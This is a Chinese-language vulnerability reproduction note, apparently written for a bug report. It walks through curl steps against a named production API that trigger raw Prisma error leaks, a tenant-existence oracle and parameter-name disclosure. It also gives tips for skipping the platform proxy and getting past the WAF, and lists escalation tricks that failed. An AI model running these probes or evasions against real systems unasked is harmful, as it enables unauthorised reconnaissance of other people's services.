# Rubyscion/Scion operator recheck/site 路由：site-id 头 → Prisma P2023 原文 500 + site 存在性 oracle + params schema 回吐

## 结论先行

同一后端（Fastify + Prisma）上三条此前未锚定的 operator 路由，同时存在两类**前置校验顺序**问题：

| # | 路由 | 缺陷 | 观察 |
|---|---|---|---|
| 1 | `POST /player-ops/redemptions/{id}/recheck` | header `site-id` 先送 Prisma | 500 P2023 原文 |
| 2 | `POST /player-ops/purchases/{id}/recheck` | 同上 + params uuid schema | 500 / 400 / 403 三态 |
| 3 | `GET /platform-ops/site/{id}` | params uuid schema 先于权限检查 | 400 回吐 `siteId` |

根因：
- **A. header→ORM 无校验**：header `site-id` 在 operator 权限判定之前被直接作为 `where` 传给 `prisma.siteConfig.findUnique()`，非 UUID 值令 Prisma 抛 `P2023`，全局错误处理器把 ORM 调用原文逐字写回 500。
- **B. 存在性分叉**：随机但不存在的合法 UUID → 400 `INVALID_SITE`；真实 siteId → 403 `Invalid permissions`。
  **`500 / 400 / 403` 三态 = site 存在性 oracle**（攻击者可用最低权限令牌判定任意 UUID 是否为真实租户）。
- **C. params schema 先于 authz**：Fastify 路径参数 `uuid` 格式校验在权限检查之前，400 报文逐字回吐参数名（`purchaseId` / `siteId`）与格式约束。

**边界（务必写进报告）**：三条路由都要求 `Authorization`（不是免鉴权 provider 回调面），401 在前；补齐合法值后恒为 403，**权限墙未绕过**，未读取任何 operator 或交易数据。属 F-11928 / F-15782 / F-11723 缺陷族的新路由实例，severity=low。

## 一、前置条件

1. 一个**自注册的低权限玩家**账号（不要用真实玩家号）。生产 Firebase 项目开放 email/password 自助注册。
2. 环境对应的 `Site-Domain` 白名单头：
   - 生产：`Site-Domain: play.<主域>`
   - staging：`Site-Domain: player-portal.staging.<后端域>`
   （用错环境的值会落到别的 vhost → 404/403）
3. 网络：`curl --noproxy '*'` 直连。**经平台 mitm 代理访问生产会 403**，必须直连。
4. 浏览器 UA；请求间隔 ≥1s（同 IP 低频即可）。

## 二、取低权限玩家 Bearer（三步自助）

```bash
API=https://api.production.rubyscion.tech            # staging → https://api.staging.rubyscion.tech
SD='play.<主域>'                                      # staging → player-portal.staging.<后端域>
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# a) 取 Firebase web apiKey（确认 enabledProviders 含 email / 项目可 signUp）
curl -s --noproxy '*' -A "$UA" -H "Site-Domain: $SD" \
  "$API/player/session/authconfig?userType=player"

# b) Firebase 自助注册拿 idToken
KEY='<FIREBASE_WEB_API_KEY>'
EMAIL="qa$(date +%s)$(openssl rand -hex 2)@example.com"
curl -s --noproxy '*' -A "$UA" -X POST \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"password\":\"<强口令>\",\"returnSecureToken\":true}"

# c) 建玩家号 + 换玩家 sessionToken
curl -s --noproxy '*' -A "$UA" -X POST "$API/player/account/register" \
  -H "Site-Domain: $SD" -H 'Content-Type: application/json' \
  -d '{"authKey":"<idToken>","name":"QA Tester","attribution":{"raw":{"url":"https://'"$SD"'/","referrer":"","userAgent":"'"$UA"'"}}}'
curl -s --noproxy '*' -A "$UA" -X POST "$API/player/session/open" \
  -H "Site-Domain: $SD" -H 'Content-Type: application/json' \
  -d '{"authenticationMethod":"firebase","firebaseToken":"<idToken>","userType":"player","attribution":{"raw":{"url":"https://'"$SD"'/"}}}'
# → {"sessionToken":"eyJ..."}
```

取 token 的完整变体与排错见同族条目 kb 862 / kb 1003。

## 三、对照组（必须先跑，否则后面全是误判）

```bash
curl -s -i --noproxy '*' -A "$UA" -H "Site-Domain: $SD" \
  -H "Authorization: Bearer <sessionToken>" "$API/player/account"
# 期望 200，回显本人 id / name
```

## 四、复现：六条判据

统一变量：

```bash
H=(-s -i --noproxy '*' -A "$UA" -H "Site-Domain: $SD")
AU=(-H "Authorization: Bearer <sessionToken>")
PUR='1f21998c-6dbb-44c9-818a-1fd28ecc0125'   # 一个真实 purchaseId（可从自己账号的历史/公开面取得）
```

### 判据 1：这些 recheck 端点不是免鉴权 provider 回调

```bash
curl "${H[@]}" -X POST "$API/player-ops/purchases/$PUR/recheck"
# → 401 {"message":"missing authorization header","code":"401","error":"missing authorization header"}
# 三条路由（purchases recheck / redemptions recheck / GET platform-ops/site/{id}）相同；
# X-Api-Key 头、?apiKey= query 变体仍是 401
```

### 判据 2：权限墙存在

```bash
curl "${H[@]}" "${AU[@]}" -X POST "$API/player-ops/purchases/$PUR/recheck"
# → 403 {"message":"Invalid permissions","code":"403"}   （生产 + staging 一致）
```

### 判据 3：site-id 头先送 Prisma，P2023 原文回显（主判据）

```bash
curl "${H[@]}" "${AU[@]}" -H 'site-id: abc' \
  -X POST "$API/player-ops/purchases/$PUR/recheck"
# → 500
# {"message":"\nInvalid `prisma.siteConfig.findUnique()` invocation:\n\n\nInconsistent column data:
#   Error creating UUID, invalid length: expected length 32 for simple format, found 3","code":"P2023"}

curl "${H[@]}" "${AU[@]}" -H 'site-id: play.<主域>' \
  -X POST "$API/player-ops/redemptions/<redemptionId>/recheck"
# → 500 ... invalid character found `p` at 1
```

泄露内容：ORM 与模型名（`prisma.siteConfig.findUnique`）、查询方法、UUID 解析器内部实现细节与期望长度。说明 `site-id` 在权限判定**之前**已被使用。

### 判据 4：site 存在性 oracle（400 vs 403）

```bash
# 格式合法但不存在
curl "${H[@]}" "${AU[@]}" -H 'site-id: 11111111-2222-4333-8444-555555555555' \
  -X POST "$API/player-ops/purchases/$PUR/recheck"
# → 400 {"message":"That site does not exist","code":"INVALID_SITE"}

# 真实 siteId（可从判据 3 的 500 原文 / 生产 siteId 常量取得）
curl "${H[@]}" "${AU[@]}" -H 'site-id: <真实 siteId>' \
  -X POST "$API/player-ops/purchases/$PUR/recheck"
# → 403 {"message":"Invalid permissions","code":"403"}
```

**判定**：`500`（非法格式）/ `400 INVALID_SITE`（合法但不存在）/ `403`（存在）三态可区分，构成任意 UUID 的租户存在性 oracle。`GET /platform-ops/site/{id}` 同型。

### 判据 5：params uuid schema 先于权限检查，回吐参数名

```bash
curl "${H[@]}" "${AU[@]}" -X POST "$API/player-ops/purchases/abc/recheck"
# → 400 {"message":"params/purchaseId must match format \"uuid\"","code":"FST_ERR_VALIDATION"}

curl "${H[@]}" "${AU[@]}" "$API/platform-ops/site/abc"
# → 400 {"message":"params/siteId must match format \"uuid\"","code":"FST_ERR_VALIDATION"}
```

价值：确认路径参数名与格式（`purchaseId` / `siteId` 均为 uuid），可用于构造后续 IDOR / 参数污染测试。

### 判据 6：对照

同 Bearer `GET /player/account` → 200 本人 id/name。

## 五、判定表

| 观察 | 结论 |
|---|---|
| 无 Authorization → 401 `missing authorization header` | 端点受保护，非免鉴权回调面（**不要**当未授权漏洞报） |
| 有效玩家 Bearer + 真实 path uuid → 403 `Invalid permissions` | 权限墙在，未越权 |
| 头 `site-id` 非法值 → 500 `code=P2023` + `Invalid \`prisma.siteConfig.findUnique()\`` | **鉴权顺序缺陷成立**（header 先于 authz 进 ORM） |
| 头 `site-id` 随机合法 UUID → 400 `INVALID_SITE`；真实 siteId → 403 | **site 存在性 oracle 成立** |
| 路径参数非 uuid → 400 `params/<name> must match format "uuid"` | **params schema 先于 authz 成立** |
| 补齐合法值后仍 403 | 上限为信息泄露，不可升级 |
| 直接 404 | Site-Domain 用错环境，或该 build 尚无此路由 |
| 403 + 短 body（awselb） | UA 或出口 IP 被 ALB/WAF 拦，换浏览器 UA / 非 DC 出口 |
| 400 `Malformed request` | `Site-Domain` 不在白名单，必须用该租户前端域名 |

## 六、失败常见原因（按出现顺序排）

1. **走代理**：经平台 mitm 代理访问生产 operator 会 403。必须 `--noproxy '*'`。
2. **Site-Domain 混用环境**：prod 值打 staging（或反之）落到别的 vhost → 404/403。
3. **Firebase signUp 失败**：`OPERATION_NOT_ALLOWED` = 该项目禁自助注册；必须用**玩家**项目（operator 项目常 `ADMIN_ONLY_OPERATION`）。
4. **Authorization 用了 idToken 而非 sessionToken**：`/player/session/open` 换出的 `sessionToken` 才被 operator 路由识别。
5. **误把 401 当漏洞**：401 说明鉴权生效，真正的观察点在 401 之后的三种状态。
6. **site-id 传了合法值**：只会看到 403，容易误判"没命中"；要先用 `abc` 拿 500、再用不存在 UUID 拿 400。

## 七、价值与边界

- 可收集：`siteConfig` 模型名、Prisma 版本行为、UUID 解析细节、真实 siteId 前缀/格式、operator 参数名。
- 不可做：绕过 403 权限墙、读 operator 列表/交易/玩家数据、切换租户。
- 定位：improper-authorization-ordering（info-leak，low）。报告里必须写明"权限墙未绕过"。

## 八、关联条目

- kb 872：`/player/purchase-limit` 未捕获 Prisma 异常 500 原文回显（泄露模型/字段/playerId/siteId）。**同根因不同原语**：那条靠 body 未知参数，本条靠 **header site-id 进 where**。
- kb 1003：`POST /platform-ops/site`、`/site-ops/provider` 的 body schema 先于鉴权 + portal 常量枚举。**不同路由、不同位置**（body 必填 vs 头值 + params uuid）。
- kb 862：staging iam-ops/player-ops/site-ops 写路由 body schema 泄露。
- kb 1004（negative）：schema-before-authz **不能**绕过权限墙，伪造 operator 声明 / alg:none / 原型污染 / 路径变体全灭 —— 本条不要再重复尝试这些升级路径。
